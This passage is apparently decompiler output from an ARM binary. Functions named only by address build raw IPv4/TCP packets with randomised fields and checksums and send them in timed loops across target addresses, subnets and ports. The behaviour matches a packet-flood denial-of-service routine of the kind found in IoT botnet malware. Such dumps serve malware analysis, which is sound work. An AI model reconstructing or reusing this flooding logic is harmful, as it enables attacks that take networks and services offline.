          uVar10 = uVar10 & uVar24;
          uVar24 = local_c58;
        }
        puVar21 = (undefined1 *)(DAT_00015ee8 + 0x15d7f);
        local_c58 = uVar24;
        if (cVar1 != ' ') {
          local_c58 = uVar22;
        }
        uVar24 = uVar10 + 1;
        local_c0c = *param_1;
        local_c08 = param_1[1];
        uStack_c04 = param_1[2];
        local_c00 = param_1[3];
        while( true ) {
          uVar33 = FUN_0004d7e4(0);
          iVar29 = (int)((ulonglong)uVar33 >> 0x20);
          bVar31 = (uint)uVar33 < uVar16;
          if (((int)(iVar29 - (iVar17 + (uint)bVar31)) < 0 ==
               (SBORROW4(iVar29,iVar17) != SBORROW4(iVar29 - iVar17,(uint)bVar31))) ||
             (*(char *)(param_1 + 5) == '\0')) break;
          uVar22 = uVar12;
          if ((int)uVar12 < (int)uVar14) {
            uVar7 = FUN_00048e30();
            FUN_00042624(uVar7,(1 - uVar12) + uVar15);
            uVar22 = extraout_r1_01 + uVar12;
          }
          uVar23 = DAT_00015ed4;
          uVar25 = param_1[0x40b];
          if ((int)uVar25 < 1) {
            if ((int)DAT_00015ed4 <= (int)uVar22) {
              uVar22 = DAT_00015ed4;
            }
            if (*(int *)(DAT_00015eec + 0x15840) == 0) {
              puVar26 = (undefined1 *)(iVar2 + 0x157a3);
              do {
                uVar3 = FUN_00048e30();
                puVar26 = puVar26 + 1;
                *puVar26 = uVar3;
              } while (puVar26 != puVar21);
              *(undefined4 *)(DAT_00015ef0 + 0x15880) = 1;
            }
            FUN_0004a5cc(auStack_bed + 1,DAT_00015ef4 + 0x15890,uVar22);
          }
          else {
            if ((int)DAT_00015ed4 <= (int)uVar25) {
              uVar25 = DAT_00015ed4;
            }
            puVar26 = auStack_bed + 1;
            FUN_0004a5cc(puVar26,(int)param_1 + 0x29,uVar25);
            uVar22 = uVar25;
            if ((param_1[7] != 0) &&
               (uVar27 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar25 < (int)uVar27)) {
              uVar22 = uVar27;
              if ((int)uVar23 <= (int)uVar27) {
                uVar22 = uVar23;
              }
              if (param_1[0x42d] == 0) {
                if ((int)uVar25 < (int)uVar22) {
                  puVar26 = puVar26 + (uVar25 - 1);
                  iVar29 = 0;
                  do {
                    FUN_00042624(iVar29,uVar25);
                    iVar29 = iVar29 + 1;
                    puVar26 = puVar26 + 1;
                    *puVar26 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_02);
                  } while (uVar22 - uVar25 != iVar29);
                }
              }
              else if ((int)uVar25 < (int)uVar22) {
                puVar26 = puVar26 + (uVar25 - 1);
                do {
                  uVar3 = FUN_00048e30();
                  puVar26 = puVar26 + 1;
                  *puVar26 = uVar3;
                } while (auStack_bed + uVar22 != puVar26);
              }
            }
          }
          puVar26 = auStack_bed + 1;
          if (*(char *)(param_1 + 10) == ' ') {
            local_c08 = FUN_00046a4c(uVar10);
            FUN_00046a70(uVar6);
            piVar8 = (int *)FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
            if (1 < iVar11) {
              puVar30 = param_1 + 0x42f;
              local_c68 = (undefined1 *)0x1;
              uVar23 = uVar6;
              do {
                do {
                  local_c08 = *puVar30;
                  FUN_00046a70(uVar23 & 0xffff);
                  uVar23 = uVar23 + 1;
                  piVar8 = (int *)FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                } while ((int)uVar23 <= (int)uVar19);
                local_c68 = (undefined1 *)((int)local_c68 + 1);
                puVar30 = puVar30 + 1;
                uVar23 = uVar6;
              } while ((int)local_c68 < iVar13);
            }
            uVar22 = DAT_00015ed4;
            if (param_1[0x4f4] != 0) {
              local_c10 = 0x10;
              do {
                piVar8 = (int *)FUN_00048158(iVar5,&local_610,uVar22,0,auStack_bfc,&local_c10);
                if (-1 < (int)piVar8) break;
                piVar8 = (int *)FUN_00043ca4();
              } while (*piVar8 == 4);
            }
LAB_00015bc0:
            if (0 < (int)uVar28) {
              uVar22 = uVar20;
              if ((int)uVar20 < (int)uVar18) {
                uVar7 = FUN_00048e30(piVar8);
                FUN_00042624(uVar7,(uVar18 + 1) - uVar20);
                uVar22 = extraout_r1_05 + uVar20;
              }
              FUN_0004db14(uVar22);
            }
          }
          else {
            if (*(char *)(param_1 + 10) == '\x1f') {
              local_c08 = FUN_00046a4c(uVar10);
              FUN_00046a70(uVar6);
              FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
              local_c08 = FUN_00046a4c(local_c58);
              piVar8 = (int *)FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
              if (1 < iVar11) {
                puVar30 = param_1 + 0x42f;
                local_c68 = (undefined1 *)0x1;
                uVar23 = uVar6;
                do {
                  do {
                    local_c08 = *puVar30;
                    FUN_00046a70(uVar23 & 0xffff);
                    uVar23 = uVar23 + 1;
                    piVar8 = (int *)FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                  } while ((int)uVar23 <= (int)uVar19);
                  local_c68 = (undefined1 *)((int)local_c68 + 1);
                  puVar30 = puVar30 + 1;
                  uVar23 = uVar6;
                } while ((int)local_c68 < iVar13);
              }
              uVar22 = DAT_00015ed4;
              if (param_1[0x4f4] != 0) {
                local_c10 = 0x10;
                do {
                  piVar8 = (int *)FUN_00048158(iVar5,&local_610,uVar22,0,auStack_bfc,&local_c10);
                  if (-1 < (int)piVar8) break;
                  piVar8 = (int *)FUN_00043ca4();
                } while (*piVar8 == 4);
              }
              goto LAB_00015bc0;
            }
            if (uVar24 < local_c58) {
              if ((int)uVar28 < 1) {
                uVar23 = uVar24;
                do {
                  local_c08 = FUN_00046a4c(uVar23);
                  uVar23 = uVar23 + 1;
                  FUN_00046a70(uVar6);
                  FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                } while (uVar23 < local_c58);
              }
              else if ((int)uVar20 < (int)uVar18) {
                uVar23 = uVar24;
                do {
                  local_c08 = FUN_00046a4c(uVar23);
                  uVar23 = uVar23 + 1;
                  FUN_00046a70(uVar6);
                  FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                  uVar7 = FUN_00048e30();
                  FUN_00042624(uVar7,(uVar18 + 1) - uVar20);
                  FUN_0004db14(extraout_r1_03 + uVar20);
                } while (uVar23 < local_c58);
              }
              else {
                uVar23 = uVar24;
                do {
                  local_c08 = FUN_00046a4c(uVar23);
                  uVar23 = uVar23 + 1;
                  FUN_00046a70(uVar6);
                  FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                  FUN_0004db14(uVar20);
                } while (uVar23 < local_c58);
              }
            }
            if (1 < iVar11) {
              local_c68 = (undefined1 *)0x1;
              puVar30 = param_1 + 0x42f;
              uVar23 = uVar6;
              do {
                do {
                  local_c08 = *puVar30;
                  FUN_00046a70(uVar23 & 0xffff);
                  uVar23 = uVar23 + 1;
                  FUN_00048c28(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                } while ((int)uVar23 <= (int)uVar19);
                local_c68 = (undefined1 *)((int)local_c68 + 1);
                puVar30 = puVar30 + 1;
                uVar23 = uVar6;
              } while ((int)local_c68 < iVar13);
            }
          }
        }
      }
      FUN_0004d814(iVar5);
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00015ef8 @ 00015ef8
// ---------------------------------------------------------

undefined4 FUN_00015ef8(int param_1)

{
  char cVar1;
  int iVar2;
  undefined1 uVar3;
  ushort uVar4;
  undefined2 uVar5;
  short sVar6;
  int iVar7;
  uint uVar8;
  undefined4 uVar9;
  int iVar10;
  undefined4 uVar11;
  ushort uVar12;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  ushort uVar13;
  uint uVar14;
  uint extraout_r2;
  uint uVar15;
  byte bVar16;
  ushort uVar17;
  uint uVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  uint uVar23;
  undefined1 *puVar24;
  int *piVar25;
  uint uVar26;
  uint uVar27;
  uint uVar28;
  undefined1 *puVar29;
  uint uVar30;
  int iVar31;
  undefined4 *puVar32;
  int iVar33;
  ushort uVar34;
  ushort uVar35;
  bool bVar36;
  longlong lVar37;
  undefined8 uVar38;
  int local_6dc;
  int local_6cc;
  uint local_6c8;
  uint local_6c4;
  uint local_6b4;
  uint local_6b0;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined4 local_688;
  undefined4 local_684;
  undefined4 local_680;
  undefined4 local_67c;
  undefined4 uStack_678;
  undefined4 uStack_674;
  undefined2 local_670 [4];
  char local_668;
  undefined1 local_667;
  short local_666;
  undefined4 local_664;
  undefined4 local_660;
  undefined2 local_65c;
  undefined2 local_65a;
  undefined4 local_658;
  undefined4 local_654;
  ushort local_650;
  undefined2 local_64e;
  short local_64c;
  undefined2 local_64a;
  undefined1 auStack_648 [1564];
  
  if (param_1 == 0) {
    return 0;
  }
  iVar7 = FUN_00048d70(2,3,6);
  if (iVar7 < 0) {
    return 0;
  }
  local_694 = 1;
  FUN_00048c60(iVar7,0,3,&local_694,4);
  local_6b4 = (uint)*(ushort *)(param_1 + 0x18);
  if ((local_6b4 == 0) && (local_6b4 = (uint)*(ushort *)(param_1 + 0x16), local_6b4 == 0)) {
    uVar14 = (uint)*(ushort *)(param_1 + 0x1a);
    if (uVar14 == 0) {
      local_6b0 = 0x28;
      local_6b4 = 0x28;
      local_6c4 = 0x28;
      goto LAB_00016024;
    }
    local_6c4 = 0x28;
LAB_00015ff8:
    local_6b4 = uVar14;
  }
  else {
    uVar14 = (uint)*(ushort *)(param_1 + 0x1a);
    local_6c4 = local_6b4;
    if (local_6b4 < 0x28) {
      local_6c4 = 0x28;
    }
    if (uVar14 != 0) goto LAB_00015ff8;
  }
  if ((int)DAT_00016fd0 <= (int)local_6b4) {
    local_6b4 = DAT_00016fd0;
  }
  if ((int)local_6b4 < 0x28) {
    local_6b4 = 0x28;
  }
  local_6b0 = local_6b4;
  if ((int)local_6b4 < (int)local_6c4) {
    local_6b0 = local_6c4;
  }
LAB_00016024:
  uVar13 = *(ushort *)(param_1 + 0x13c0);
  if (uVar13 == 0) {
    uVar12 = 1;
    uVar4 = 0;
    uVar13 = 0;
    uVar17 = 0;
    uVar34 = 0;
    uVar35 = 0;
  }
  else {
    uVar35 = uVar13 >> 1 & 1;
    uVar12 = uVar13 >> 4 & 1;
    uVar4 = uVar13 >> 3 & 1;
    uVar34 = uVar13 >> 2 & 1;
    uVar17 = uVar13 & 1;
    uVar13 = uVar13 >> 5 & 1;
  }
  local_650 = uVar17 << 8 | 0x50 | uVar35 << 9 | uVar34 << 10 | uVar4 << 0xb | uVar12 << 0xc |
              uVar13 << 0xd | local_650 & (ushort)DAT_00016fa8;
  uVar14 = *(uint *)(param_1 + 0x1104) & ~((int)*(uint *)(param_1 + 0x1104) >> 0x1f);
  local_65a = *(undefined2 *)(param_1 + 2);
  local_68c = *(undefined4 *)(param_1 + 4);
  local_690 = CONCAT22(local_65a,2);
  uVar30 = *(uint *)(param_1 + 0x1100);
  local_684 = 0;
  local_670[0] = 0x45;
  local_667 = 6;
  local_688 = 0;
  local_670[3] = 0;
  local_654 = 0;
  local_64a = 0;
  local_660 = local_68c;
  lVar37 = FUN_0004d7e4();
  lVar37 = lVar37 + (ulonglong)*(uint *)(param_1 + 0x10);
  uVar18 = (uint)lVar37;
  iVar19 = (int)((ulonglong)lVar37 >> 0x20);
  iVar20 = *(int *)(param_1 + 0x10f8);
  iVar21 = iVar20;
  if (iVar20 < 1) {
    iVar21 = 1;
  }
  uVar8 = FUN_00048128(*(undefined2 *)(param_1 + 2));
  iVar2 = DAT_00016fac;
  uVar22 = *(uint *)(param_1 + 0x10fc);
  if ((int)*(uint *)(param_1 + 0x10fc) <= (int)uVar8) {
    uVar22 = uVar8;
  }
  uVar23 = uVar30 & ~((int)uVar30 >> 0x1f);
  if (*(char *)(param_1 + 0x28) == '\0') {
    if (*(char *)(param_1 + 0x14) != '\0') {
      puVar24 = (undefined1 *)(DAT_00016fac + 0x16757);
      piVar25 = (int *)(DAT_00016fb0 + 0x16194);
      do {
        uVar38 = FUN_0004d7e4(0);
        iVar10 = (int)((ulonglong)uVar38 >> 0x20);
        bVar36 = (uint)uVar38 < uVar18;
        if ((int)(iVar10 - (iVar19 + (uint)bVar36)) < 0 ==
            (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar36))) break;
        uVar27 = local_6c4;
        if ((int)local_6c4 < (int)local_6b4) {
          uVar9 = FUN_00048e30();
          FUN_00042624(uVar9,(local_6b0 + 1) - local_6c4);
          uVar27 = extraout_r1 + local_6c4;
        }
        uVar26 = *(uint *)(param_1 + 0x102c);
        if ((int)uVar26 < 1) {
          uVar15 = DAT_00016fd0;
          if ((int)uVar27 < (int)DAT_00016fd0) {
            uVar15 = uVar27;
          }
          if (*piVar25 == 0) {
            puVar29 = (undefined1 *)(iVar2 + 0x1617b);
            do {
              uVar3 = FUN_00048e30();
              puVar29 = puVar29 + 1;
              *puVar29 = uVar3;
            } while (puVar29 != puVar24);
            *(undefined4 *)(DAT_00016fb4 + 0x1623c) = 1;
          }
          FUN_0004a5cc(auStack_648,DAT_00016fb8 + 0x1624c,uVar15);
        }
        else {
          if ((int)DAT_00016fd0 <= (int)uVar26) {
            uVar26 = DAT_00016fd0;
          }
          FUN_0004a5cc(auStack_648,param_1 + 0x29,uVar26);
          uVar15 = uVar26;
          if ((*(int *)(param_1 + 0x1c) != 0) &&
             (uVar27 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar26 < (int)uVar27)) {
            if ((int)DAT_00016fd0 <= (int)uVar27) {
              uVar27 = DAT_00016fd0;
            }
            uVar15 = uVar27;
            if (*(int *)(param_1 + 0x10b4) == 0) {
              if ((int)uVar26 < (int)uVar27) {
                puVar29 = (undefined1 *)((int)local_670 + uVar26 + 0x27);
                iVar10 = 0;
                do {
                  FUN_00042624(iVar10,uVar26);
                  iVar10 = iVar10 + 1;
                  puVar29 = puVar29 + 1;
                  *puVar29 = *(undefined1 *)(param_1 + 0x29 + extraout_r1_02);
                } while (iVar10 != uVar27 - uVar26);
              }
            }
            else if ((int)uVar26 < (int)uVar27) {
              puVar29 = (undefined1 *)((int)local_670 + uVar26 + 0x27);
              do {
                uVar3 = FUN_00048e30();
                puVar29 = puVar29 + 1;
                *puVar29 = uVar3;
              } while (puVar29 != auStack_648 + (uVar27 - 1));
            }
          }
        }
        local_670[1] = FUN_00046a70(uVar15 + 0x28 & 0xffff);
        uVar5 = FUN_00048e30();
        local_670[2] = FUN_00046a70(uVar5);
        iVar10 = FUN_00048e30();
        bVar16 = (byte)iVar10 & 0x3f;
        if (iVar10 < 1) {
          bVar16 = -(-(byte)iVar10 & 0x3f);
        }
        local_668 = bVar16 + 0x40;
        local_6dc = 0;
        do {
          if (iVar20 < 2) {
            uVar9 = *(undefined4 *)(param_1 + 4);
          }
          else {
            uVar9 = *(undefined4 *)(param_1 + 0x10b8 + local_6dc * 4);
          }
          uVar27 = uVar8;
          do {
            local_68c = uVar9;
            local_660 = uVar9;
            local_65a = FUN_00046a70(uVar27 & 0xffff);
            uVar5 = FUN_00046a70(uVar27 & 0xffff);
            local_690 = CONCAT22(uVar5,(undefined2)local_690);
            local_664 = FUN_000307cc(param_1 + 0x1108);
            sVar6 = *(short *)(param_1 + 0x20);
            if (sVar6 == 0) {
              sVar6 = FUN_00048e30();
            }
            local_65c = FUN_00046a70(sVar6);
            FUN_00048e30();
            local_658 = FUN_00046a4c();
            iVar10 = FUN_00048e30();
            local_64e = FUN_00046a70(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_00016fbc >>
                                                    0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                     0xffff);
            local_666 = 0;
            local_64c = 0;
            local_666 = FUN_0001b12c(local_670,0x14);
            local_64c = FUN_0001b19c(&local_65c,uVar15 + 0x14,local_664,local_660,6);
            FUN_00048c28(iVar7,local_670,uVar15 + 0x28,0x4000,&local_690,0x10);
            if (0 < (int)uVar30) {
              uVar26 = uVar23;
              if ((int)uVar23 < (int)uVar14) {
                uVar11 = FUN_00048e30(uVar23);
                FUN_00042624(uVar11,(uVar14 + 1) - uVar23);
                uVar26 = extraout_r1_00 + uVar23;
              }
              FUN_0004db14(uVar26);
            }
            uVar27 = uVar27 + 1;
          } while ((int)uVar27 <= (int)uVar22);
          local_6dc = local_6dc + 1;
        } while (iVar21 != local_6dc);
      } while (*(char *)(param_1 + 0x14) != '\0');
    }
  }
  else {
    uVar27 = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
    iVar2 = DAT_00016fc0;
    cVar1 = *(char *)(param_1 + 0x28);
    uVar15 = extraout_r2;
    uVar26 = uVar27;
    if (cVar1 != ' ') {
      uVar26 = -1 << (uint)(byte)(0x20 - cVar1);
      uVar15 = ~uVar26 | uVar27;
      uVar27 = uVar27 & uVar26;
      uVar26 = local_6c8;
    }
    local_6c8 = uVar26;
    if (cVar1 != ' ') {
      local_6c8 = uVar15;
    }
    local_680 = local_690;
    local_67c = local_68c;
    uStack_678 = local_688;
    uStack_674 = local_684;
    if (*(char *)(param_1 + 0x14) != '\0') {
      puVar24 = (undefined1 *)(DAT_00016fc0 + 0x16b2b);
      piVar25 = (int *)(DAT_00016fc4 + 0x16568);
      do {
        uVar38 = FUN_0004d7e4(0);
        iVar10 = (int)((ulonglong)uVar38 >> 0x20);
        bVar36 = (uint)uVar38 < uVar18;
        if ((int)(iVar10 - (iVar19 + (uint)bVar36)) < 0 ==
            (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar36))) break;
        uVar26 = local_6c4;
        if ((int)local_6c4 < (int)local_6b4) {
          uVar9 = FUN_00048e30();
          FUN_00042624(uVar9,(local_6b0 + 1) - local_6c4);
          uVar26 = extraout_r1_01 + local_6c4;
        }
        uVar15 = *(uint *)(param_1 + 0x102c);
        if ((int)uVar15 < 1) {
          uVar28 = DAT_00016fd0;
          if ((int)uVar26 < (int)DAT_00016fd0) {
            uVar28 = uVar26;
          }
          if (*piVar25 == 0) {
            puVar29 = (undefined1 *)(iVar2 + 0x1654f);
            do {
              uVar3 = FUN_00048e30();
              puVar29 = puVar29 + 1;
              *puVar29 = uVar3;
            } while (puVar29 != puVar24);
            *(undefined4 *)(DAT_00016fc8 + 0x1661c) = 1;
          }
          FUN_0004a5cc(auStack_648,DAT_00016fcc + 0x1662c,uVar28);
        }
        else {
          if ((int)DAT_00016fd0 <= (int)uVar15) {
            uVar15 = DAT_00016fd0;
          }
          FUN_0004a5cc(auStack_648,param_1 + 0x29,uVar15);
          uVar28 = uVar15;
          if ((*(int *)(param_1 + 0x1c) != 0) &&
             (uVar26 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar15 < (int)uVar26)) {
            if ((int)DAT_00016fd0 <= (int)uVar26) {
              uVar26 = DAT_00016fd0;
            }
            uVar28 = uVar26;
            if (*(int *)(param_1 + 0x10b4) == 0) {
              if ((int)uVar15 < (int)uVar26) {
                puVar29 = (undefined1 *)((int)local_670 + uVar15 + 0x27);
                iVar10 = 0;
                do {
                  FUN_00042624(iVar10,uVar15);
                  iVar10 = iVar10 + 1;
                  puVar29 = puVar29 + 1;
                  *puVar29 = *(undefined1 *)(param_1 + 0x29 + extraout_r1_03);
                } while (iVar10 != uVar26 - uVar15);
              }
            }
            else if ((int)uVar15 < (int)uVar26) {
              puVar29 = (undefined1 *)((int)local_670 + uVar15 + 0x27);
              do {
                uVar3 = FUN_00048e30();
                puVar29 = puVar29 + 1;
                *puVar29 = uVar3;
              } while (auStack_648 + (uVar26 - 1) != puVar29);
            }
          }
        }
        uVar26 = uVar28 + 0x28;
        local_670[1] = FUN_00046a70(uVar26 & 0xffff);
        if (*(char *)(param_1 + 0x28) == ' ') {
          local_67c = FUN_00046a4c(uVar27);
          local_660 = local_67c;
          uVar5 = FUN_00048e30();
          local_670[2] = FUN_00046a70(uVar5);
          local_664 = FUN_000307cc(param_1 + 0x1108);
          iVar10 = FUN_00048e30();
          bVar16 = (byte)iVar10 & 0x3f;
          sVar6 = *(short *)(param_1 + 0x20);
          if (iVar10 < 1) {
            bVar16 = -(-(byte)iVar10 & 0x3f);
          }
          local_668 = bVar16 + 0x40;
          if (sVar6 == 0) {
            sVar6 = FUN_00048e30();
          }
          local_65c = FUN_00046a70(sVar6);
          iVar33 = uVar28 + 0x14;
          FUN_00048e30();
          local_658 = FUN_00046a4c();
          iVar10 = FUN_00048e30();
          local_64e = FUN_00046a70(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_00016fbc >> 0x2d
                                                  ) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U & 0xffff)
          ;
          local_666 = 0;
          local_64c = 0;
          local_666 = FUN_0001b12c(local_670,0x14);
          local_64c = FUN_0001b19c(&local_65c,iVar33,local_664,local_660,6);
          uVar9 = FUN_00048c28(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
          if (1 < iVar20) {
            puVar32 = (undefined4 *)(param_1 + 0x10bc);
            local_6cc = 1;
            do {
              uVar15 = uVar8;
              do {
                local_67c = *puVar32;
                local_660 = local_67c;
                local_65a = FUN_00046a70(uVar15 & 0xffff);
                local_664 = FUN_000307cc(param_1 + 0x1108);
                sVar6 = *(short *)(param_1 + 0x20);
                if (sVar6 == 0) {
                  uVar5 = FUN_00048e30();
                  local_65c = FUN_00046a70(uVar5);
                  local_666 = sVar6;
                  local_64c = sVar6;
                  local_666 = FUN_0001b12c(local_670,0x14);
                  local_64c = FUN_0001b19c(&local_65c,iVar33,local_664,local_660,6);
                }
                else {
                  local_65c = FUN_00046a70(sVar6);
                  local_666 = 0;
                  local_64c = 0;
                  local_666 = FUN_0001b12c(local_670,0x14);
                  local_64c = FUN_0001b19c(&local_65c,iVar33,local_664,local_660,6);
                }
                uVar15 = uVar15 + 1;
                uVar9 = FUN_00048c28(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
              } while ((int)uVar15 <= (int)uVar22);
              local_6cc = local_6cc + 1;
              puVar32 = puVar32 + 1;
            } while (local_6cc < iVar21);
          }
LAB_00016cd4:
          if (0 < (int)uVar30) {
            uVar26 = uVar23;
            if ((int)uVar23 < (int)uVar14) {
              uVar9 = FUN_00048e30(uVar9);
              FUN_00042624(uVar9,(uVar14 + 1) - uVar23);
              uVar26 = extraout_r1_04 + uVar23;
            }
            FUN_0004db14(uVar26);
          }
        }
        else {
          if (*(char *)(param_1 + 0x28) == '\x1f') {
            local_67c = FUN_00046a4c(uVar27);
            local_660 = local_67c;
            uVar5 = FUN_00048e30();
            local_670[2] = FUN_00046a70(uVar5);
            iVar33 = param_1 + 0x1108;
            local_664 = FUN_000307cc(iVar33);
            iVar10 = FUN_00048e30();
            bVar16 = (byte)iVar10 & 0x3f;
            sVar6 = *(short *)(param_1 + 0x20);
            if (iVar10 < 1) {
              bVar16 = -(-(byte)iVar10 & 0x3f);
            }
            local_668 = bVar16 + 0x40;
            if (sVar6 == 0) {
              sVar6 = FUN_00048e30();
            }
            local_65c = FUN_00046a70(sVar6);
            iVar31 = uVar28 + 0x14;
            FUN_00048e30();
            local_658 = FUN_00046a4c();
            iVar10 = FUN_00048e30();
            local_64e = FUN_00046a70(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_00016fbc >>
                                                    0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                     0xffff);
            local_666 = 0;
            local_64c = 0;
            local_666 = FUN_0001b12c(local_670,0x14);
            local_64c = FUN_0001b19c(&local_65c,iVar31,local_664,local_660,6);
            uVar9 = FUN_00048c28(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
            if (0 < (int)uVar30) {
              uVar15 = uVar23;
              if ((int)uVar23 < (int)uVar14) {
                uVar9 = FUN_00048e30(uVar9);
                FUN_00042624(uVar9,(uVar14 + 1) - uVar23);
                uVar15 = extraout_r1_05 + uVar23;
              }
              FUN_0004db14(uVar15);
            }
            local_67c = FUN_00046a4c(local_6c8);
            local_660 = local_67c;
            uVar5 = FUN_00048e30();
            local_670[2] = FUN_00046a70(uVar5);
            local_664 = FUN_000307cc(iVar33);
            iVar10 = FUN_00048e30();
            bVar16 = (byte)iVar10 & 0x3f;
            if (iVar10 < 1) {
              bVar16 = -(-(byte)iVar10 & 0x3f);
            }
            local_668 = bVar16 + 0x40;
            sVar6 = *(short *)(param_1 + 0x20);
            if (sVar6 == 0) {
              sVar6 = FUN_00048e30();
            }
            local_65c = FUN_00046a70(sVar6);
            FUN_00048e30();
            local_658 = FUN_00046a4c();
            iVar10 = FUN_00048e30();
            local_64e = FUN_00046a70(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_00016fbc >>
                                                    0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                     0xffff);
            local_666 = 0;
            local_64c = 0;
            local_666 = FUN_0001b12c(local_670,0x14);
            local_64c = FUN_0001b19c(&local_65c,iVar31,local_664,local_660,6);
            uVar9 = FUN_00048c28(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
            if (1 < iVar20) {
              puVar32 = (undefined4 *)(param_1 + 0x10bc);
              local_6cc = 1;
              do {
                uVar15 = uVar8;
                do {
                  local_67c = *puVar32;
                  local_660 = local_67c;
                  local_65a = FUN_00046a70(uVar15 & 0xffff);
                  local_664 = FUN_000307cc(iVar33);
                  sVar6 = *(short *)(param_1 + 0x20);
                  if (sVar6 == 0) {
                    uVar5 = FUN_00048e30();
                    local_65c = FUN_00046a70(uVar5);
                    local_666 = sVar6;
                    local_64c = sVar6;
                    local_666 = FUN_0001b12c(local_670,0x14);
                    local_64c = FUN_0001b19c(&local_65c,iVar31,local_664,local_660,6);
                  }
                  else {
                    local_65c = FUN_00046a70();
                    local_666 = 0;
                    local_64c = 0;
                    local_666 = FUN_0001b12c(local_670,0x14);
                    local_64c = FUN_0001b19c(&local_65c,iVar31,local_664,local_660,6);
                  }
                  uVar15 = uVar15 + 1;
                  uVar9 = FUN_00048c28(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
                } while ((int)uVar15 <= (int)uVar22);
                local_6cc = local_6cc + 1;
                puVar32 = puVar32 + 1;
              } while (local_6cc < iVar21);
            }
            goto LAB_00016cd4;
          }
          if (uVar27 + 1 < local_6c8) {
            uVar15 = uVar27 + 1;
            do {
              local_67c = FUN_00046a4c(uVar15);
              uVar15 = uVar15 + 1;
              local_660 = local_67c;
              uVar5 = FUN_00048e30();
              local_670[2] = FUN_00046a70(uVar5);
              local_664 = FUN_000307cc(param_1 + 0x1108);
              iVar10 = FUN_00048e30();
              bVar16 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar16 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar16 + 0x40;
              sVar6 = *(short *)(param_1 + 0x20);
              if (sVar6 == 0) {
                sVar6 = FUN_00048e30();
              }
              local_65c = FUN_00046a70(sVar6);
              FUN_00048e30();
              local_658 = FUN_00046a4c();
              iVar10 = FUN_00048e30();
              local_64e = FUN_00046a70(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_00016fbc >>
                                                      0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                       0xffff);
              local_666 = 0;
              local_64c = 0;
              local_666 = FUN_0001b12c(local_670,0x14);
              local_64c = FUN_0001b19c(&local_65c,uVar28 + 0x14,local_664,local_660,6);
              FUN_00048c28(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
            } while (uVar15 < local_6c8);
          }
          if (1 < iVar20) {
            puVar32 = (undefined4 *)(param_1 + 0x10bc);
            local_6cc = 1;
            do {
              uVar15 = uVar8;
              do {
                local_67c = *puVar32;
                local_660 = local_67c;
                local_65a = FUN_00046a70(uVar15 & 0xffff);
                local_664 = FUN_000307cc(param_1 + 0x1108);
                if (*(short *)(param_1 + 0x20) == 0) {
                  uVar5 = FUN_00048e30();
                  local_65c = FUN_00046a70(uVar5);
                }
                else {
                  local_65c = FUN_00046a70();
                }
                local_64c = 0;
                local_666 = local_64c;
                local_666 = FUN_0001b12c(local_670,0x14);
                uVar15 = uVar15 + 1;
                local_64c = FUN_0001b19c(&local_65c,uVar28 + 0x14,local_664,local_660,6);
                FUN_00048c28(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
              } while ((int)uVar15 <= (int)uVar22);
              local_6cc = local_6cc + 1;
              puVar32 = puVar32 + 1;
            } while (local_6cc < iVar21);
          }
        }
      } while (*(char *)(param_1 + 0x14) != '\0');
    }
  }
  FUN_0004d814(iVar7);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_000170d4 @ 000170d4
// ---------------------------------------------------------

void FUN_000170d4(int param_1,int param_2,int param_3,int param_4,int param_5)

{
  byte bVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  int iVar4;
  int iVar5;
  
  if (param_4 < 1) {
    iVar5 = param_5;
    do {
      *(char *)(param_1 + 8) = (char)iVar5;
      iVar4 = iVar5 + 2;
      *(byte *)(param_1 + 5) = (byte)((uint)iVar5 >> 0x18) & 0x7f;
      *(char *)(param_1 + 6) = (char)((uint)iVar5 >> 0x10);
      *(char *)(param_1 + 7) = (char)((uint)iVar5 >> 8);
      param_1 = param_1 + param_3;
      iVar5 = iVar4;
    } while (iVar4 != param_5 + param_2 * 2);
    return;
  }
  param_4 = param_1 + param_4;
  iVar5 = param_5;
  do {
    iVar4 = iVar5 + 2;
    bVar1 = (byte)((uint)iVar5 >> 0x18) & 0x7f;
    uVar2 = (undefined1)((uint)iVar5 >> 0x10);
